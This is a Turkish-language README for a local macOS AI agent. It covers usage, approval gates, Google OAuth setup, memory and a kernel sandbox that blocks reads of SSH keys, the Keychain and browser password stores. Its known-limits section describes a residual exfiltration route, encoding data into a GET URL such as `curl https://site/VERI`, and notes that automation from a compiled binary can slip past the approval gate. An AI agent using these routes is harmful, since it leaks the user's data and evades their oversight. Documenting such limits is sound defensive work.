# Yerel Ajan V3 — kullanım

Çıkarım Qwen4 ve oMLX üzerinde, konuşma tanıma yerel Whisper ile çalışır. Web araştırması
dış sitelere ve seçilen arama sağlayıcılarına sorgu gönderir. Google araçları ayrı OAuth izni gerektirir.
[Canlı uygulama denetimi](MVP.md) bu Mac üzerindeki son gözlemleri, [önceki rapor](DENETIM.md) ilk sürümü kapsar.

## Nereden açılır

| Yol | Nasıl | Onaylar |
|---|---|---|
| Native macOS arayüzü | `ajan-ui` (veya `~/YerelAjan-V3/bin/ajan-ui` / `macos/build/YerelAjan.app`) | Uygulama içi onay penceresi (`Vazgeç` / `Onayla`, 120 sn) |
| Bas-konuş | `ajan --ses` veya sohbette `/ses` | Önce duyulan metni, sonra gerekiyorsa eylemi onayla |
| Ses dosyası | `ajan --ses-dosya ~/komut.wav` | Metni onaylamadan komut çalışmaz |
| Terminal sohbeti | `ajan` | terminalde `e/H` |
| Tek istek | `ajan "İndirilenler'deki PDF'leri Faturalar klasörüne taşı"` | terminalde |
| Kısayol (⌃Space) | Raycast → Script Commands → Add Directory → `~/YerelAjan-V3/raycast`, "Ajan" komutuna ⌃Space ata (isteğe bağlı "Ajan Arayüzü" komutu native uygulamayı açar) | macOS penceresi |
| Planlı | "her sabah 08:30'da gelen kutumu özetle" de | macOS penceresi (2 dk yanıt yoksa yapılmaz) |

- **Ekran kontrolü** için “Bilgisayarımı kullan” diye başlayabilirsin. Qwen4 uygun uygulamayı seçer.
  Her adım Freefall Drive ile bir uygulamada çalışır. İsim veya koordinat vermen gerekmez.
  Aynı uygulamada birden çok belge varsa doğru pencereyi önde bırak. “Önce mevcut değeri oku”
  dersen Freefall özel uygulama görüntüsünden erişilebilirlik ve OCR metnini alabilir.
  Gerçek fare ve klavye kullanılır. Eylemden sonra beklenen yeni ekran değeri kontrol edilir.
  Eşleşme olmazsa sonraki adım durur. Görünen değer diske yazıldığını kanıtlamaz.
  “Kaydetme” koşulunda otomatik kaydı önlemek için ekran değişikliği başlatılmaz.
  `ayar.json` içindeki `"bilgisayar_arkaplan": true` seçeneği eski arka plan moduna geçirir.
  Hedef uygulamasız genel ekran yakalama ayrı onay ister. Özel Freefall akışı tek uygulama ister.
- Bas-konuş V1 içindeki yerel kayıt düğmesini ve Terminal mikrofon iznini kullanır. En fazla 60 saniye
  basılı tut. Kayıt geçici dizinde işlenir. Bu komut ses dosyasının yanına metin yazmaz.
- **Ctrl-C** çalışan görevi durdurur (ekran kontrolü dahil). Ekran sürülürken **fareye/klavyeye dokunman** kontrolü
  sana geri verir; **Esc×2** her şeyi durdurur.
- Normal sohbetin son 12 mesajı yerel oturum dosyasında kalabilir. 15 dakika yeniden kullanma
  sınırıdır. Hassas sayılan görevlerde dosya kaldırılır ve açık sohbet yalnız bellekte kalır (`--yeni` ile sıfırla, sohbette `/yeni`).
- Durum kontrolü: `ajan durum`.

## Örnekler
- "Masaüstündeki ekran görüntülerini Resimler/Ekran altında aya göre klasörle"
- "Bu PDF'i oku ve 5 maddede özetle: ~/Downloads/rapor.pdf"
- "satis.csv'de bölgelere göre ortalama ve standart sapma çıkar, grafiği kaydet"
- "Gmail’de son toplantı yazışmasını bul ve takvimimdeki ilk etkinlikle karşılaştır" (bağlantı gerekir)
- "Yarınki toplantının saat değişikliğini bildiren kısa bir metin hazırla" (yerel yanıt)
- "~/kod/proje deposunda log çağrılarını logging modülüne taşı, testleri çalıştır" → ayrı dal + worktree, push onaylı
- "YouTube'da 'swift concurrency' ara ve en çok izleneni aç"
- "Bilgisayarımı kullan. Önce 12 ile 17’yi ekranda çarp. Sonucu açık boş hesap.txt belgesine yaz."
- "Bilgisayarımı kullan. Safari’de açık sayfanın Bul alanına proje kodu yaz, alanı açık bırak."
- "Bundan sonra özetleri madde madde ver, hatırla"

## Ne serbest, ne sorulur
Serbest: okuma, arama, dosya oluşturma/düzenleme (üzerine yazmadan önce otomatik yedek `~/.yerelajan/yedek`),
taşıma, bağlı Gmail ve Takvimde okuma, belge/hesap/kod (ayrı dalda), uygulama/sekme açma, ekran
kullanımı, indirme (https'ten git clone, curl/wget GET, pip install, `npm install --ignore-scripts`, yt-dlp).

Google bağlantısı varsayılan olarak salt okunur. Yazma kapsamıyla bağlandığında **her yazma için**
hedef ve içeriği inceleyip onayla. Düz metin Gmail taslağı oluşturma, ileti gönderme, iletiyi Çöp'e taşıma,
birincil takvimde tekil etkinlik oluşturma, davetli ekleme ve etkinlik silme desteklenir.
Gmail'de kalıcı silme yoktur. HTML, ek ve yinelenen etkinlikler kapsam dışıdır.
Sunucu ayrıca onay isterse bu kez yalnız tek çağrı için izin verilir. Eksik hedef veya uzun önizleme
işlemi durdurur. Belirsiz bir sonuçta göndermeyi veya kaydı yeniden istemeden önce Google'dan kontrol et.
Zamanlı görevlerde Google yazması ve masaüstü denetimi kapalıdır.

Merkezi onay isteyen işlemler
- kullanıcı dosyalarını Çöp’e taşıma, `git push` ve geçmişi silen Git işlemleri
- ağ üzerinden veri gönderen komutlar, sistem ayarı/disk/süreç komutları, Kestirme çalıştırma, betik/paket açma;
- `brew install/upgrade/…`, docker/tmux/screen gibi komutu korumalı alanın dışında çalıştıran araçlar, Terminal'de
  betik açma;
- ekranda Gönder/Sil/Öde/Giriş benzeri düğmeler; terminalden ya da Python'dan arayüz otomasyonu (onay kapısını
  atlayabileceği için);
- kabuk/git ayar dosyalarına ve oturum açılışı (LaunchAgents) klasörüne yazma;
- dışarıdan okunan bir içerikten (web, e-posta, dosya) sonra, sen "hatırla" demeden kalıcı hafızaya yazma;
- terminalin `onayli` çalıştırması (aşağıya bak).

Parola, kart veya doğrulama kodu gereken adımları kendin tamamla. Kritik eylem defteri daha önce
başarıyla yapılan bir işlemi 24 saat içinde yinelemek istersen tekrar onay ister. Yarım kalan
veya belirsiz kaydedilen işlemleri önce hedef sistemden kontrol et. İptal daha önce uygulanmış
bir işlemi geri almaz. Birden çok ajan aynı ekranı eşzamanlı kullanmamalı.

Terminal çekirdek (sandbox) kuralları, komut nasıl yazılırsa yazılsın (`bash -c`, `python -c`, betik…):
- Onaysız komut ana klasördeki kişisel alanlarda (Belgeler, Masaüstü, projeler, harici diskler, uygulama verileri)
  **yeni dosya oluşturabilir ama mevcut dosyayı değiştiremez, silemez, üzerine taşıyamaz**; ajanın kendi dalındaki
  (`ajan/…`) çalışma ağacı hariç. Dosya düzenleme yedekli `dosya_duzenle`/`dosya_yaz` araçlarıyla yapılır.
- Onaysız komut ağa yalnız izin listesindeki biçimlerle çıkar: https adresine curl/wget GET (dosya okuyan seçenekler
  hariç), https'ten yeni `git clone`, `pip install <paket>`, `npm install --ignore-scripts`, yt-dlp. Python/betik,
  `npm install` (paket betikleri çalışır), `git pull`, bilinmeyen program ağa çıkamaz; DNS sorgusu da kapalıdır.
- `kur && çalıştır` gibi basit zincirler adım adım çalışır: indirme adımı ağlı, kod çalıştıran adım ağsız.
- `git clone` kullanıcı klasörüne de onaysız yapılabilir (izin yalnız komutun oluşturduğu yeni klasör için).
  Senin mevcut depolarında `git status/log/diff` serbest; depoyu değiştiren git komutları (commit, merge, checkout,
  pull…) sorulur. Kod işleri ayrı `ajan/` worktree'sinde serbest yapılır.
- Bunlar bir işi engellerse ajan komutu `onayli=true` ile senin onayına sunar; onaylarsan ağ ve mevcut dosyalara yazma yetkileri genişler.
- Her durumda: `~/.ssh`, Anahtar Zinciri, tarayıcı çerez/parola veritabanları, parola yöneticileri, kabuk geçmişi
  okunamaz; ajanın kendi kodu, ayarı, defteri ve yedekleri değiştirilemez; Belgeler/Masaüstü/İndirilenler/iCloud'da
  silme yalnız Çöp'e taşıyarak yapılır. Anahtar/token/parola içeren ortam değişkenleri komutlara aktarılmaz.
  Korunan klasörlerin üst klasörleri yeniden adlandırılamaz. Onaysız komut hiçbir depoya git kancası (`.git/hooks`)
  yazamaz. Ajan worktree'sinden ana deponun dalları, ayarı ve kancaları değiştirilemez.

## Kurulum adımları (bir kez)
1. **Google** için [kişisel masaüstü istemcisi oluştur](https://console.cloud.google.com/auth/overview/personal?apis=ws%2Cwsmcp%2Ctasksmcp&clientType=desktop&isAgent=true).
   JSON dosyasını yerel olarak indir. `ajan google-bagla "/dosyanın/tam/yolu.json"` komutunu çalıştır.
   Bu komut `gmail.readonly` ve `calendar.events.readonly` ister. Kontrollü yazma için
   `ajan --yazma google-bagla "/dosyanın/tam/yolu.json"` ile `gmail.modify` ve `calendar.events` istenir.
   Bunlar Google düzeyinde geniş kapsamlardır. Yerel izin listesi eylemleri sınırlar.
   Salt okumaya dönmek için Google hesabındaki uygulama erişimini kaldırıp ilk komutla tekrar bağlan.
   PKCE ile yerel dönüş adresi kullanılır. Belirteç macOS Anahtar Zinciri'nde YerelAjan.V3 altında kalır.
   `ajan durum` kaydı denetler. Fiilî erişimi sınamak için bir okuma isteği gerekir.
   [Google kurulum kılavuzu](https://developers.google.com/workspace/guides/configure-mcp-servers)
   gerekli servisleri ve kişisel hesap adımlarını açıklar.
2. **Raycast kısayolu**: yukarıdaki tablo. Ekran görevlerinin ⌃Space'ten de çalışması için Sistem Ayarları →
   Gizlilik ve Güvenlik → **Erişilebilirlik** ve **Ekran ve Sistem Ses Kaydı** listelerinde Raycast'i aç (terminalden
   kullanıyorsan aynı izinler terminal uygulamanda, ör. Ghostty, gerekir).
3. İsteğe bağlı `~/.yerelajan/ayar.json`:
   ```json
   {"hafiza_kasasi": "~/Obsidian/Kasa/Ajan",
    "bilgisayar_arkaplan": false,
    "arama": {"searxng": "http://127.0.0.1:8888", "exa_anahtar": "", "tavily_anahtar": "", "kapali": []},
    "serbest_kestirmeler": ["Hava Durumu"],
    "openalex_anahtar": ""}
   ```
   Ücretli/anahtarlı arama sağlayıcıları yalnız buraya anahtar yazarsan devreye girer.

## Hafıza
`~/.yerelajan/hafiza/` Obsidian kasası olarak açılabilir (ya da `hafiza_kasasi` ile kendi kasanın içine al).
Her konu bir not; gözlemler `- [kategori] olgu (tarih)`. Değişen bilginin eskisi silinmez, üstü çizilip tarihlenir.
`is-akislari/` otomatik oluşturulabilen yöntemleri, `gorevler/` araç adları ile görev durumunu içerir.
Hassas bilgi filtresi kusursuz değildir. Parolaları ve anahtarları komuta yazma.
Oturum geçmişi, görev kaydı ve kalıcı tercihler ayrıdır. Yeni oturumda yöntem adını kullanabilir
veya önceki işi tarif edebilirsin. Öğrenme her görevde yapılmaz. Yöntem ve tercihler eylem izni vermez.
Yerel arayüz bağlantısı için `ajan stdio` komutunun [ileti biçimine](MVP.md) bak.

## Native macOS 26 arayüzü (`YerelAjan.app`)

macOS 26+ (Tahoe) üzerinde çalışan, `bin/ajan stdio` JSONL köprüsüne doğrudan bağlanan yerel SwiftUI/AppKit arayüzüdür. Tasarım ve erişilebilirlik kararları [UI_DESIGN.md](UI_DESIGN.md), protokol ve süreç yaşam döngüsü [UI_ARCHITECTURE.md](UI_ARCHITECTURE.md), doğrulama sonuçları [UI_TEST_REPORT.md](UI_TEST_REPORT.md) dosyalarındadır.

### Başlatma ve derleme
- Açmak için: `ajan-ui` (veya `~/YerelAjan-V3/bin/ajan-ui`, ya da doğrudan `open ~/YerelAjan-V3/macos/build/YerelAjan.app`).
- Yeniden derlemek için: `~/YerelAjan-V3/bin/ajan-ui --derle` (veya `~/YerelAjan-V3/macos/scripts/build-app.sh`).
- Menü çubuğunda (`smallcircle.filled.circle` simgesi) aynı `ajan stdio` oturumunu paylaşan hızlı erişim paneli bulunur. Sistem geneli çakışan global kısayol kaydedilmez.
- Kısayollar: `Return` gönder, `⇧Return` / `⌥Return` yeni satır, `⌘.` aktif görevi durdur, `⌘N` yeni sohbet, `⌘1` Sohbet, `⌘2` Hafıza, `⌘R` bağlantıyı yenile, onay penceresinde `Esc` Vazgeç.

### Raycast uyumu
- Mevcut `raycast/ajan.sh` ("Ajan", `⌃Space`) akışı **değiştirilmemiştir** ve aynen çalışmaya devam eder.
- İsteğe bağlı olarak aynı `raycast/` klasöründeki `raycast/ajan-arayuz.sh` ("Ajan Arayüzü") komutuyla Raycast içinden native `YerelAjan.app` penceresi açılabilir (isteğe bağlı metin giriş alanına yerleştirilir, otomatik çalıştırılmaz).

### İzinler ve güvenlik
- `YerelAjan.app` kendi başına Tam Disk Erişimi, yardımcı servis (LaunchAgent), geniş sandbox istisnası veya Erişilebilirlik/Ekran Kaydı istemez; tüm ekran sürüşü backend'in Freefall güvenlik kapısı ve `freefall-client` üzerinden yürür.
- Arayüz günlüklerine (`OSLog`) kullanıcı metni, model yanıtı, OAuth belirteci, ekran içeriği veya tam araç parametreleri yazılmaz.
- Onay pencereleri (özellikle Gmail ve Takvim yazmaları) eksiksiz gösterilir, gizlenmez ve otomatik onaylanmaz.

### Sorun giderme
- **Bağlantı kesildi uyarısı:** Üst şeritteki `Yeniden Bağlan` düğmesine basın (`⌘R`). `bin/ajan durum` ile `oMLX` sunucusunun `127.0.0.1:18588` üzerinde çalıştığını denetleyin.
- **Derleme hatası (Xcode yok):** Uygulama yalnız Apple Command Line Tools (Swift 6.3+, macOS 26 SDK) ile derlenir; `xcodebuild` gerekmez.
- **Kaldırma / arayüzü geri alma:**
  - Yalnız başlatıcı bağlantısını ve derlenmiş uygulamayı kaldırmak için:
    `rm -f ~/.local/bin/ajan-ui && rm -rf ~/YerelAjan-V3/macos/build ~/YerelAjan-V3/macos/.build`
  - Tüm UI + `stdio` değişikliklerini önceki V3 temel sürümüne (`169edaf`) döndürmek için:
    `cd ~/YerelAjan-V3 && git status --short && git reset --hard 169edaf` (veriler `~/.yerelajan` altında korunur).

## Testler
- `bin/gece-testi [tur]`: birim testleri + 22 uçtan uca senaryo (gerçek yerel model, sentetik veri, tüm onaylar
  reddedilir, Google sahte sunucu, ekran yalnız FixtureApp içinde). Testler atlanırsa çıkış kodu 2 olur. Rapor: `tests/sonuclar/<zaman>/rapor.md`.
- Hızlı: `.venv/bin/python -I -m pytest tests/test_birim.py -q`

## Geri dönüş
Ajan ve Freefall için birlikte [geri dönüş adımları](MVP.md) uygulanır.
V1 (`~/YerelAjan-20261221`), V2 (`~/YerelAjan-V2`) ve oMLX ayarlarına dokunulmadı. V3'ü kaldırmak için
`~/.local/bin/ajan` bağlantısını sil; veriler `~/.yerelajan` altında.

## Bilinen sınırlar
- Tek ekran: harici monitördeki pencereler görülmez (Freefall tek ekran yakalar).
- Model kuyruğu tek: ekran görevi sırasında Freefall'ın planlayıcısı, karar modeli ve beyin aynı modeli sırayla
  kullanır; ekran görevleri 10–60 sn sürebilir.
- Uygulama kapsamı dışındaki tam ekran işlerinde AX tablosu yoktur. Küçük hedefler, aynı adlı iki pencere
  ve katmanlı menülerde isabet garantisi yoktur. Görüntü aynı uygulamanın birden çok penceresini içerebilir.
- Ekran görevleri kullanıcı fareye/klavyeye dokununca durur. Gece ya da ekran kilitliyken ekran işi yapılamaz
  (gözetimsiz testler bu senaryoları "atlandı" diye raporlar).
- Terminalden arayüz otomasyonunun yakalanması metin ve betik incelemesine dayanır: derlenmiş bir ikili dosyayla
  yapılan otomasyonu göremez (çekirdek erişilebilirlik API'sini engelleyemiyor).
- Kalan sızdırma yolu: model bir veriyi bilerek bir web adresinin içine yazarsa (ör. `curl https://site/VERI`) bu bir
  GET isteğidir ve engellenmez; parola/anahtar/kart biçimindeki değerler süzülür, düz kişisel metin süzülemez.
- Onaysız terminal komutu kişisel alanlarda yeni oluşturduğu dosyayı da ikinci kez açıp yazamaz (çekirdek "yeni"
  ile "mevcut"u açılış anında ayırır); böyle araçlar `onayli` çalıştırma ister ya da çıktıyı geçici klasöre yazar.
- Freefall odak bilinmediğinde Enter için gereksiz onay isteyebilir (beyin bu yüzden düğme adını tercih eder).
- İptal (Ctrl-C) model akışını, terminal komutlarını ve ekran görevini durdurmayı dener. ffmpeg/Whisper/Kestirme/tarayıcı
  gibi uzun araç adımları ise o adım bitince durur. Açık bir onay penceresi iptalle kapanmaz (2 dk sonra kendiliğinden
  "Vazgeç" sayılır).
- Google etiket listesi ve dar filtreli Takvim sorgusu canlı sınandı. Yazma testleri sentetik ve
  reddedilen isteklerle sınırlıdır. Gerçek gönderim, davet ve silme yapılmadı.
- Zotero kurulu değil (araç hazır; Zotero açılınca çalışır). Docling eklenmedi (taranmış/karmaşık PDF'lerde
  MarkItDown zayıf kalabilir).
